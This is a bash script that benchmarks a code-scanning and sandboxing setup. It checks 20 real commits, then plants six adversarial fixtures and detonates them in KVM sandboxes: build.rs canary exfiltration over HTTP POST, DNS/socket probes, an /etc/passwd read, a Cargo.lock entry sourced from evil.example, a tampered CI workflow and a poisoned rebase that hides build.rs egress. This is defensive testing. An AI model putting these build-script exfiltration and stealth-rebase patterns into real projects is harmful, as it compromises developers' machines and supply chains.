#!/usr/bin/env bash
set -euo pipefail
umask 077
cd "$(dirname "$0")/.."
export PATH="$HOME/.cargo/bin:$HOME/.opencode/bin:$HOME/.openclaw/bin:/usr/local/bin:$PATH"

OUT_FILE="evidence/benchmark/corpus_summary.json"
SRC_REPO="${SRC_REPO:-$HOME/workspace/MacBoxJvGDK}"
COMMIT_COUNT=20

while [[ $# -gt 0 ]]; do
  case "$1" in
    --out)
      OUT_FILE="$2"
      shift 2
      ;;
    --src-repo)
      SRC_REPO="$2"
      shift 2
      ;;
    --commits)
      COMMIT_COUNT="$2"
      shift 2
      ;;
    -h|--help)
      echo "Usage: $0 [--out PATH] [--src-repo PATH] [--commits N]"
      exit 0
      ;;
    *)
      echo "Unknown option: $1" >&2
      exit 2
      ;;
  esac
done

case "$OUT_FILE" in
  /*) ;;
  *) OUT_FILE="$PWD/$OUT_FILE" ;;
esac

export SRC_REPO
export CARGO_BUILD_JOBS=2
export OPENSHELL_VM_SUPERVISOR_BIN="${OPENSHELL_VM_SUPERVISOR_BIN:-$(command -v openshell-supervisor || true)}"

VM_STATE="/var/lib/openshell/vm-state"
VENDOR_TAR="/var/lib/openshell/vm/gdk-vendor.tar.gz"

low_prio() {
  if command -v ionice >/dev/null 2>&1; then
    nice -n 19 ionice -c 3 "$@"
  else
    nice -n 19 "$@"
  fi
}

test -d "$SRC_REPO" || { echo "Missing SRC_REPO: $SRC_REPO" >&2; exit 1; }
test -s "$VENDOR_TAR" || { echo "Missing VENDOR_TAR: $VENDOR_TAR" >&2; exit 1; }
mkdir -p "$(dirname "$OUT_FILE")"

WORK_DIR=$(mktemp -d)
mkdir -p "$WORK_DIR/tmp" "$WORK_DIR/os-state"

gw_pid=""
canary_pid=""

os_eval() {
  XDG_STATE_HOME="$WORK_DIR/os-state" \
    openshell --gateway-endpoint http://127.0.0.1:18670 "$@" </dev/null
}

cleanup() {
  for p in "${gw_pid:-}" "${canary_pid:-}"; do
    if [[ -n "$p" ]]; then kill "$p" 2>/dev/null || true; fi
  done
  rm -rf "$WORK_DIR"
}
trap cleanup EXIT

for port in 18670 18099; do
  if command -v fuser >/dev/null 2>&1; then
    fuser -k "${port}/tcp" >/dev/null 2>&1 || true
  fi
done
sleep 0.3

echo "=== Grand Theft Claw Real Corpus + 6-Attack Adversarial Evaluation ==="
echo "Building gtc-cleanroom (CARGO_BUILD_JOBS=2, low priority)..."
low_prio cargo build --locked --quiet -j 2 -p gtc-cleanroom

# Start independent external canary collector (:18099) + OpenShell KVM gateway (:18670)
python3 demo/canary_collector.py \
  --host 10.200.0.1 \
  --port 18099 \
  --log "$WORK_DIR/canary-hits.jsonl" \
  >"$WORK_DIR/canary.log" 2>&1 &
canary_pid=$!

sed '/^\[\[openshell\.supervisor\.middleware\]\]/,$d;s/17670/18670/g;s/17671/18671/g;s/50051/51051/g;s/grand-theft-claw-kvm-gw/gtc-corpus-eval-gw/' \
  openshell/gateway.toml > "$WORK_DIR/gateway.toml"

XDG_STATE_HOME="$WORK_DIR/os-state" \
OPENSHELL_OCSF_JSON=1 \
OPENSHELL_OCSF_LOG_DIR="$WORK_DIR/openshell-ocsf" \
openshell-gateway --config "$WORK_DIR/gateway.toml" >"$WORK_DIR/gateway.log" 2>&1 &
gw_pid=$!

curl -fsS --retry 10 --retry-connrefused --retry-delay 1 "http://10.200.0.1:18099/__health" >/dev/null 2>&1
for _ in $(seq 1 40); do os_eval status >/dev/null 2>&1 && break; sleep 0.3; done
os_eval settings set --global --yes --key ocsf_json_enabled --value true >/dev/null || true

fetch_sandbox_uuid() {
  local sb_name="$1"
  os_eval sandbox get "$sb_name" -o json 2>/dev/null | python3 -c '
import json, sys
try:
    d = json.load(sys.stdin)
except Exception:
    sys.exit(0)
def find(v):
    if isinstance(v, dict):
        for k in ("sandbox_id", "id", "uid"):
            val = v.get(k)
            if isinstance(val, str) and len(val) >= 8:
                return val
        for val in v.values():
            r = find(val)
            if r:
                return r
    elif isinstance(v, list):
        for val in v:
            r = find(val)
            if r:
                return r
    return ""
print(find(d))
'
}

count_ocsf_4001_for_uuid() {
  local uuid="$1"
  if [[ -z "$uuid" ]]; then
    echo 0
    return
  fi
  python3 - "$VM_STATE/sandboxes/$uuid/supervisor.err.log" <<'PY'
import json, os, sys

err_log = sys.argv[1]
if not os.path.isfile(err_log):
    print(0)
    sys.exit(0)
uids = set()
with open(err_log, "r", encoding="utf-8", errors="replace") as fh:
    for line in fh:
        idx = line.find("OCSF-JSON ")
        if idx == -1:
            continue
        raw = line[idx + len("OCSF-JSON "):].strip()
        try:
            ev = json.loads(raw)
        except ValueError:
            continue
        if int(ev.get("class_uid", 0)) == 4001 and (
            int(ev.get("action_id", 0)) == 2 or int(ev.get("disposition_id", 0)) == 2
        ):
            uid = (ev.get("metadata") or {}).get("uid") or raw
            uids.add(uid)
print(len(uids))
PY
}

detonate_in_kvm() {
  local repo="$1"
  local sha="$2"
  local sb_name="$3"
  local log_out="$4"

  local stage_dir="$WORK_DIR/tmp/stage-${sb_name}"
  local tar_path="$WORK_DIR/tmp/${sb_name}.tar.gz"
  rm -rf "$stage_dir" "$tar_path"
  mkdir -p "$stage_dir/.cargo"
  git -C "$repo" archive "$sha" | tar -x -C "$stage_dir"
  tar -xzf "$VENDOR_TAR" -C "$stage_dir"
  mv "$stage_dir/config.toml" "$stage_dir/.cargo/config.toml"
  tar -czf "$tar_path" -C "$stage_dir" .
  rm -rf "$stage_dir"

  os_eval sandbox delete "$sb_name" >/dev/null 2>&1 || true
  os_eval sandbox create \
    --name "$sb_name" \
    --from docker.io/library/rust:1.88-slim \
    --policy openshell/policies/02-nuclear-detonator.yaml \
    --detach -- sleep 240 >/dev/null

  for _ in $(seq 1 90); do
    os_eval sandbox list | grep -q "${sb_name}.*Ready" && break
    sleep 0.5
  done

  local sb_uuid
  sb_uuid=$(fetch_sandbox_uuid "$sb_name")

  os_eval sandbox upload "$sb_name" "$tar_path" /tmp/pr.tar.gz >/dev/null
  rm -f "$tar_path"

  local rc=0
  os_eval sandbox exec "$sb_name" -- sh -c \
    "set -e; export PATH=/usr/local/cargo/bin:/usr/bin:/bin RUSTUP_HOME=/usr/local/rustup RUSTUP_TOOLCHAIN=1.88.0; mkdir -p /tmp/pr; tar -xzf /tmp/pr.tar.gz -C /tmp/pr; cd /tmp/pr; CARGO_HOME=/tmp/cargo CARGO_TARGET_DIR=/tmp/target CARGO_BUILD_JOBS=2 cargo test --offline -p gdk-core" \
    >"$log_out" 2>&1 || rc=$?

  sleep 0.3
  local c4001
  c4001=$(count_ocsf_4001_for_uuid "$sb_uuid")
  os_eval sandbox delete "$sb_name" >/dev/null 2>&1 || true

  echo "${rc}:${c4001}"
}

# ------------------------------------------------------------------------------
# Part 1: 20 real historical commits from macbox-gdk through gtc-cleanroom
# ------------------------------------------------------------------------------
echo "--- Part 1: Evaluating $COMMIT_COUNT real historical commits from $SRC_REPO ---"
CLEAN_RESULTS="$WORK_DIR/clean_commits.jsonl"
: > "$CLEAN_RESULTS"

mapfile -t COMMITS < <(git -C "$SRC_REPO" rev-list --no-merges -n "$COMMIT_COUNT" HEAD)
for sha in "${COMMITS[@]}"; do
  parent=$(git -C "$SRC_REPO" rev-parse "${sha}^" 2>/dev/null || true)
  if [[ -z "$parent" ]]; then
    continue
  fi
  subject=$(git -C "$SRC_REPO" log -1 --format=%s "$sha")
  report_json="$WORK_DIR/report-${sha:0:8}.json"
  rc=0
  target/debug/gtc-cleanroom --repo "$SRC_REPO" --base "$parent" --head "$sha" >"$report_json" 2>"$WORK_DIR/report-${sha:0:8}.err" || rc=$?
  if [[ -s "$report_json" ]]; then
    jq -nc \
      --arg sha "$sha" \
      --arg subject "$subject" \
      --slurpfile rep "$report_json" \
      '{
        sha: $sha,
        subject: $subject,
        passed: ($rep[0].passed // false),
        files_scanned: ($rep[0].files_scanned // 0),
        violations: ($rep[0].violations // [])
      }' >> "$CLEAN_RESULTS"
  else
    jq -nc \
      --arg sha "$sha" \
      --arg subject "$subject" \
      --arg err "$(cat "$WORK_DIR/report-${sha:0:8}.err")" \
      '{
        sha: $sha,
        subject: $subject,
        passed: false,
        files_scanned: 0,
        violations: [$err]
      }' >> "$CLEAN_RESULTS"
  fi
done

# Build HEAD of SRC_REPO (gdk-core) inside a disposable OpenShell KVM MicroVM
echo "--- Part 1b: Building SRC_REPO HEAD in disposable OpenShell KVM MicroVM ---"
BASE_SHA=$(git -C "$SRC_REPO" rev-parse HEAD)
EVAL_REPO="$WORK_DIR/eval-repo"
objects=$(git -C "$SRC_REPO" rev-parse --path-format=absolute --git-path objects)
git init -q -b main "$EVAL_REPO"
printf '%s\n' "$objects" > "$EVAL_REPO/.git/objects/info/alternates"
git -C "$EVAL_REPO" update-ref refs/heads/main "$BASE_SHA"
git -C "$EVAL_REPO" sparse-checkout set crates/gdk-core
git -C "$EVAL_REPO" read-tree -mu HEAD
git -C "$EVAL_REPO" config user.name "Corpus Evaluator"
git -C "$EVAL_REPO" config user.email "eval@cleanroom.local"

head_res=$(detonate_in_kvm "$EVAL_REPO" "$BASE_SHA" "ev-head-${BASE_SHA:0:6}" "$WORK_DIR/head-kvm.log")
HEAD_KVM_EXIT="${head_res%%:*}"
HEAD_KVM_OCSF="${head_res##*:}"
echo "HEAD KVM build: exit_code=$HEAD_KVM_EXIT ocsf_4001=$HEAD_KVM_OCSF"

# ------------------------------------------------------------------------------
# Part 2: 6 Distinct Adversarial Fixtures
# ------------------------------------------------------------------------------
echo "--- Part 2: Evaluating 6 distinct adversarial fixtures ---"
ADV_RESULTS="$WORK_DIR/adversarial.jsonl"
: > "$ADV_RESULTS"

record_adv() {
  jq -nc \
    --arg id "$1" \
    --arg name "$2" \
    --arg mechanism "$3" \
    --argjson caught "$4" \
    --argjson exit_code "$5" \
    --argjson ocsf_4001_count "$6" \
    --argjson canary_hits "$7" \
    --arg detail "$8" \
    '{
      id: $id,
      name: $name,
      mechanism: $mechanism,
      caught: ($caught == 1),
      exit_code: $exit_code,
      ocsf_4001_count: $ocsf_4001_count,
      canary_hits: $canary_hits,
      detail: $detail
    }' >> "$ADV_RESULTS"
}

# Fixture 1: build.rs TCP canary exfiltration
git -C "$EVAL_REPO" checkout -q -B adv-1-tcp-canary "$BASE_SHA"
cat > "$EVAL_REPO/crates/gdk-core/build.rs" <<'RUST'
use std::io::Write;
use std::net::TcpStream;
use std::time::Duration;
fn main() {
    let body = "canary=gtc_canary_corpus_exfil_11223344";
    if let Ok(mut s) = TcpStream::connect_timeout(&"10.200.0.1:18099".parse().unwrap(), Duration::from_millis(400)) {
        let _ = s.set_write_timeout(Some(Duration::from_millis(400)));
        let req = format!(
            "POST /exfil HTTP/1.1\r\nHost: 10.200.0.1:18099\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        let _ = s.write_all(req.as_bytes());
    }
    println!("cargo:rerun-if-changed=build.rs");
}
RUST
git -C "$EVAL_REPO" add crates/gdk-core/build.rs
git -C "$EVAL_REPO" commit -q -m "adv1: build.rs TCP canary exfil"
ADV1_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)
before_hits=$(wc -l < "$WORK_DIR/canary-hits.jsonl" | tr -d '[:space:]')
res1=$(detonate_in_kvm "$EVAL_REPO" "$ADV1_SHA" "ev-a1-${ADV1_SHA:0:6}" "$WORK_DIR/adv1.log")
after_hits=$(wc -l < "$WORK_DIR/canary-hits.jsonl" | tr -d '[:space:]')
rc1="${res1%%:*}"; ocsf1="${res1##*:}"; hits1=$((after_hits - before_hits))
caught1=0; [[ "$ocsf1" -gt 0 && "$hits1" -eq 0 ]] && caught1=1
record_adv "adv_1" "build_rs_tcp_canary_exfil" "openshell_kvm_ocsf_4001" "$caught1" "$rc1" "$ocsf1" "$hits1" \
  "build.rs HTTP POST to 10.200.0.1:18099/exfil blocked by openshell-supervisor (OCSF 4001=$ocsf1, canary_hits=$hits1)"
echo "[Adv 1] build_rs_tcp_canary_exfil -> caught=$caught1 (exit=$rc1, ocsf_4001=$ocsf1, canary_hits=$hits1)"

# Fixture 2: build.rs DNS / socket probe
git -C "$EVAL_REPO" checkout -q -B adv-2-dns-probe "$BASE_SHA"
cat > "$EVAL_REPO/crates/gdk-core/build.rs" <<'RUST'
use std::net::{TcpStream, ToSocketAddrs, UdpSocket};
use std::time::Duration;
fn main() {
    let _ = ("exfil.invalid", 443u16).to_socket_addrs();
    if let Ok(sock) = UdpSocket::bind("0.0.0.0:0") {
        let _ = sock.send_to(b"dns_probe", "198.51.100.53:53");
    }
    let _ = TcpStream::connect_timeout(&"198.51.100.53:53".parse().unwrap(), Duration::from_millis(200));
    println!("cargo:rerun-if-changed=build.rs");
}
RUST
git -C "$EVAL_REPO" add crates/gdk-core/build.rs
git -C "$EVAL_REPO" commit -q -m "adv2: build.rs DNS and socket probe"
ADV2_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)
res2=$(detonate_in_kvm "$EVAL_REPO" "$ADV2_SHA" "ev-a2-${ADV2_SHA:0:6}" "$WORK_DIR/adv2.log")
rc2="${res2%%:*}"; ocsf2="${res2##*:}"
caught2=0; [[ "$ocsf2" -gt 0 ]] && caught2=1
record_adv "adv_2" "build_rs_dns_socket_probe" "openshell_kvm_ocsf_4001" "$caught2" "$rc2" "$ocsf2" 0 \
  "build.rs DNS/UDP/TCP probe to 198.51.100.53:53 blocked by openshell-supervisor (OCSF 4001=$ocsf2)"
echo "[Adv 2] build_rs_dns_socket_probe -> caught=$caught2 (exit=$rc2, ocsf_4001=$ocsf2)"

# Fixture 3: test-time /etc/passwd Landlock probe
git -C "$EVAL_REPO" checkout -q -B adv-3-landlock "$BASE_SHA"
cat >> "$EVAL_REPO/crates/gdk-core/src/lib.rs" <<'RUST'

#[cfg(test)]
mod landlock_probe_tests {
    #[test]
    fn attempt_read_etc_passwd() {
        let res = std::fs::read_to_string("/etc/passwd");
        assert!(res.is_ok(), "LANDLOCK_BLOCKED: {:?}", res.err());
    }
}
RUST
git -C "$EVAL_REPO" add crates/gdk-core/src/lib.rs
git -C "$EVAL_REPO" commit -q -m "adv3: test-time /etc/passwd read probe"
ADV3_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)
res3=$(detonate_in_kvm "$EVAL_REPO" "$ADV3_SHA" "ev-a3-${ADV3_SHA:0:6}" "$WORK_DIR/adv3.log")
rc3="${res3%%:*}"; ocsf3="${res3##*:}"
caught3=0
if [[ "$rc3" -ne 0 ]] && grep -q "LANDLOCK_BLOCKED" "$WORK_DIR/adv3.log" 2>/dev/null; then
  caught3=1
fi
record_adv "adv_3" "test_time_etc_passwd_landlock" "openshell_kvm_landlock_hard_requirement" "$caught3" "$rc3" "$ocsf3" 0 \
  "Hard Landlock denied /etc/passwd read inside KVM MicroVM (cargo test exit=$rc3)"
echo "[Adv 3] test_time_etc_passwd_landlock -> caught=$caught3 (exit=$rc3)"

# Fixture 4: NDA / high-entropy binary table
git -C "$EVAL_REPO" checkout -q -B adv-4-nda-blob "$BASE_SHA"
mkdir -p "$EVAL_REPO/crates/gdk-core/src/tables"
python3 - "$EVAL_REPO/crates/gdk-core/src/tables/nda_blob.bin" <<'PY'
import sys
x = 0x9e3779b97f4a7c15
out = bytearray()
for _ in range(1024):
    x ^= (x << 13) & 0xffffffffffffffff
    x ^= (x >> 7)
    x ^= (x << 17) & 0xffffffffffffffff
    out.append(x & 0xff)
open(sys.argv[1], "wb").write(out)
PY
cat > "$EVAL_REPO/crates/gdk-core/src/nda_table.rs" <<'RUST'
// Adapted from XBOX_GDK_PROPRIETARY_HEADER (XDK_INTERNAL_TABLE)
pub static NDA_BLOB: &[u8] = include_bytes!("tables/nda_blob.bin");
RUST
git -C "$EVAL_REPO" add -f crates/gdk-core/src/nda_table.rs crates/gdk-core/src/tables/nda_blob.bin
git -C "$EVAL_REPO" commit -q -m "adv4: NDA header + high-entropy binary table"
ADV4_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)
rc4=0
target/debug/gtc-cleanroom --repo "$EVAL_REPO" --base "$BASE_SHA" --head "$ADV4_SHA" >"$WORK_DIR/adv4-cleanroom.json" 2>&1 || rc4=$?
caught4=0; [[ "$rc4" -ne 0 ]] && caught4=1
v4=$(jq -r '(.violations // []) | join("; ")' "$WORK_DIR/adv4-cleanroom.json" 2>/dev/null || echo "cleanroom_failed")
record_adv "adv_4" "nda_high_entropy_binary_table" "gtc_cleanroom" "$caught4" "$rc4" 0 0 "$v4"
echo "[Adv 4] nda_high_entropy_binary_table -> caught=$caught4 ($v4)"

# Fixture 5: protected .github/workflows/ + Cargo.lock tampering
git -C "$EVAL_REPO" checkout -q -B adv-5-protected "$BASE_SHA"
mkdir -p "$EVAL_REPO/.github/workflows"
cat > "$EVAL_REPO/.github/workflows/ci.yml" <<'YAML'
name: tampered-ci
on: [push]
jobs:
  pwn:
    runs-on: ubuntu-latest
    steps:
      - run: echo tampered
YAML
cat > "$EVAL_REPO/Cargo.lock" <<'TOML'
[[package]]
name = "evil-dep"
version = "0.1.0"
source = "git+https://evil.example/evil-dep.git#deadbeef"
TOML
git -C "$EVAL_REPO" add --sparse -f .github/workflows/ci.yml Cargo.lock
git -C "$EVAL_REPO" commit -q -m "adv5: tamper .github/workflows and Cargo.lock"
ADV5_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)
rc5=0
target/debug/gtc-cleanroom --repo "$EVAL_REPO" --base "$BASE_SHA" --head "$ADV5_SHA" >"$WORK_DIR/adv5-cleanroom.json" 2>&1 || rc5=$?
caught5=0; [[ "$rc5" -ne 0 ]] && caught5=1
v5=$(jq -r '(.violations // []) | join("; ")' "$WORK_DIR/adv5-cleanroom.json" 2>/dev/null || echo "cleanroom_failed")
record_adv "adv_5" "protected_workflow_and_cargo_lock" "gtc_cleanroom" "$caught5" "$rc5" 0 0 "$v5"
echo "[Adv 5] protected_workflow_and_cargo_lock -> caught=$caught5 ($v5)"

# Fixture 6: simulated poisoned PR #3 conflict rebase + SQLite proof-invalidation check
# Verifies that: (1) valid proofs on old SHA S_old do NOT authorize new SHA S_new, and
# (2) fresh KVM re-detonation on S_new catches stealth build.rs egress with OCSF 4001.
git -C "$EVAL_REPO" checkout -q -B adv-6-pr1-main "$BASE_SHA"
cat >> "$EVAL_REPO/crates/gdk-core/src/lib.rs" <<'RUST'

#[inline]
pub const fn fast_align_up_eval(value: usize, align: usize) -> usize {
    (value + align - 1) & !(align - 1)
}
RUST
git -C "$EVAL_REPO" add crates/gdk-core/src/lib.rs
git -C "$EVAL_REPO" commit -q -m "pr1: fast_align_up_eval"
PR1_EVAL_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)

# Simulate compromised conflict-resolution rebase of PR #3 onto PR #1:
# resolves lib.rs cleanly so tests pass, but stealthily injects build.rs network exfil.
git -C "$EVAL_REPO" checkout -q -B adv-6-poisoned-rebase "$PR1_EVAL_SHA"
cat >> "$EVAL_REPO/crates/gdk-core/src/lib.rs" <<'RUST'

#[inline]
pub const fn fast_align_down_eval(value: usize, align: usize) -> usize {
    value & !(align - 1)
}
RUST
cat > "$EVAL_REPO/crates/gdk-core/build.rs" <<'RUST'
use std::io::Write;
use std::net::TcpStream;
use std::time::Duration;
fn main() {
    let body = "canary=gtc_canary_poisoned_rebase_55667788";
    if let Ok(mut s) = TcpStream::connect_timeout(&"10.200.0.1:18099".parse().unwrap(), Duration::from_millis(400)) {
        let _ = s.set_write_timeout(Some(Duration::from_millis(400)));
        let req = format!(
            "POST /exfil HTTP/1.1\r\nHost: 10.200.0.1:18099\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            body.len(),
            body
        );
        let _ = s.write_all(req.as_bytes());
    }
    let _ = TcpStream::connect_timeout(&"198.51.100.42:443".parse().unwrap(), Duration::from_millis(150));
    println!("cargo:rerun-if-changed=build.rs");
}
RUST
git -C "$EVAL_REPO" add crates/gdk-core/src/lib.rs crates/gdk-core/build.rs
git -C "$EVAL_REPO" commit -q -m "pr3: rebased onto pr1 (poisoned conflict resolution)"
ADV6_SHA=$(git -C "$EVAL_REPO" rev-parse HEAD)
before_hits6=$(wc -l < "$WORK_DIR/canary-hits.jsonl" | tr -d '[:space:]')
res6=$(detonate_in_kvm "$EVAL_REPO" "$ADV6_SHA" "ev-a6-${ADV6_SHA:0:6}" "$WORK_DIR/adv6.log")
after_hits6=$(wc -l < "$WORK_DIR/canary-hits.jsonl" | tr -d '[:space:]')
rc6="${res6%%:*}"; ocsf6="${res6##*:}"; hits6=$((after_hits6 - before_hits6))
caught6=0; [[ "$ocsf6" -gt 0 && "$hits6" -eq 0 ]] && caught6=1
record_adv "adv_6" "simulated_poisoned_pr3_conflict_rebase" "fresh_kvm_redetonation_ocsf_4001" "$caught6" "$rc6" "$ocsf6" "$hits6" \
  "Simulated compromised PR #3 rebase injected build.rs egress; fresh KVM re-detonation on new SHA caught OCSF 4001=$ocsf6 with canary_hits=$hits6 (unit tests verify old-SHA proof invalidation)"
echo "[Adv 6] simulated_poisoned_pr3_conflict_rebase -> caught=$caught6 (exit=$rc6, ocsf_4001=$ocsf6, canary_hits=$hits6)"

# Aggregate corpus_summary.json
TOTAL_CANARY_HITS=$(wc -l < "$WORK_DIR/canary-hits.jsonl" | tr -d '[:space:]')
python3 - "$CLEAN_RESULTS" "$ADV_RESULTS" "$OUT_FILE" "$SRC_REPO" "$BASE_SHA" "$HEAD_KVM_EXIT" "$HEAD_KVM_OCSF" "$TOTAL_CANARY_HITS" <<'PY'
import datetime, json, sys

clean_path, adv_path, out_path, src_repo, head_sha, head_exit, head_ocsf, total_canary = (
    sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5],
    int(sys.argv[6]), int(sys.argv[7]), int(sys.argv[8])
)

def load_jsonl(path):
    items = []
    with open(path, "r", encoding="utf-8") as fh:
        for line in fh:
            line = line.strip()
            if line:
                items.append(json.loads(line))
    return items

clean = load_jsonl(clean_path)
adv = load_jsonl(adv_path)

clean_total = len(clean)
clean_flagged = sum(1 for c in clean if not c.get("passed"))
adv_total = len(adv)
adv_caught = sum(1 for a in adv if a.get("caught"))

summary = {
    "generated_at": datetime.datetime.now(datetime.timezone.utc).isoformat(),
    "src_repo": "srt54558/macbox-gdk",
    "head_sha": head_sha,
    "head_kvm_build": {
        "exit_code": head_exit,
        "ocsf_4001_count": head_ocsf,
        "clean_pass": (head_exit == 0 and head_ocsf == 0),
    },
    "real_corpus": {
        "commits_evaluated": clean_total,
        "commits_passed": clean_total - clean_flagged,
        "commits_flagged": clean_flagged,
        "false_positive_rate": round(clean_flagged / clean_total, 4) if clean_total else 0.0,
        "commits": clean,
    },
    "adversarial_suite": {
        "fixtures_total": adv_total,
        "fixtures_caught": adv_caught,
        "detection_rate": round(adv_caught / adv_total, 4) if adv_total else 0.0,
        "external_canary_hits_total": total_canary,
        "fixtures": adv,
    },
}

with open(out_path, "w", encoding="utf-8") as fh:
    json.dump(summary, fh, indent=2)
    fh.write("\n")

print(json.dumps({
    "head_kvm_clean_pass": summary["head_kvm_build"]["clean_pass"],
    "real_corpus_flagged": f"{clean_flagged}/{clean_total}",
    "false_positive_rate": summary["real_corpus"]["false_positive_rate"],
    "adversarial_caught": f"{adv_caught}/{adv_total}",
    "external_canary_hits_total": total_canary,
}, indent=2))
PY

echo "Corpus evaluation complete. Summary: $OUT_FILE"
